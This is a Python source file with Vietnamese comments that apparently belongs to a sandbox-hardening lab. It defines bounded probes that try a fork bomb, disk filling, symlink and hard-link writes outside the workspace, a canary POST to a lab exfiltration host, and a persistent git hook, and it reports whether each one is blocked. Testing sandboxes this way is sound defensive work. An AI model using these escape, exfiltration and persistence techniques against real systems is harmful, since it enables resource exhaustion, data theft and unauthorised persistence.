"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
GIT_HOOK = os.environ.get(
    "D24_GIT_HOOK",
    os.path.join(os.path.dirname(WORKSPACE), ".git", "hooks", "d24-probe"),
)


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    """Chỉ EPERM/EACCES/EROFS mới là "blocked" — đúng lỗi do lớp phòng thủ tạo ra.

    Lỗi khác (EXDEV, ENOENT...) là "error": probe không chứng minh được gì. Trước
    đây mọi OSError đều bị tính là blocked; trên Linux, tạo hard link xuyên mount
    trả EXDEV nên probe báo blocked giả.
    """
    try:
        make_link(OUTSIDE, link)
    except OSError as e:
        if e.errno in (errno.EPERM, errno.EACCES, errno.EROFS):
            return "blocked"
        return f"error: {type(e).__name__}: {e}"
    try:
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.EPERM, errno.EACCES, errno.EROFS):
            return "blocked"
        return f"error: {type(e).__name__}: {e}"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """Tạo hard link mới tới file ngoài workspace.

    Đây là phép thử yếu trên Linux: link xuyên mount có thể trả EXDEV (lỗi môi
    trường, không phải phòng thủ) → "error". Giới hạn thật của srt là hard link
    CÓ SẴN từ trước; xem evidence pre-existing hard link trong REPORT.
    """
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


def git_hook_probe() -> str:
    """Kỳ vọng: .git/hooks nằm ngoài vùng ghi → không cài được hook để tồn tại lâu dài.

    Ghi một hook nhỏ, vô hại vào `.git/hooks` của repo lab rồi xóa nó. Chỉ tính
    "blocked" với EROFS/EACCES/EPERM — đúng các lỗi mà lớp phòng thủ (read-only
    mount hoặc filesystem confinement) tạo ra. ENOENT/ENOTDIR (ví dụ chạy ở thư
    mục không phải git repo) là "error", không phải blocked thật.
    """
    existed = os.path.lexists(GIT_HOOK)              # không xóa hook có sẵn của người khác
    try:
        with open(GIT_HOOK, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(GIT_HOOK, 0o755)
        return "LEAKED"                              # hook tồn tại qua lần chạy sau
    except OSError as e:
        if e.errno in (errno.EROFS, errno.EACCES, errno.EPERM):
            return "blocked"
        return f"error: {type(e).__name__}: {e}"
    finally:
        if not existed:
            try:
                if os.path.lexists(GIT_HOOK):
                    os.remove(GIT_HOOK)
            except OSError:
                pass
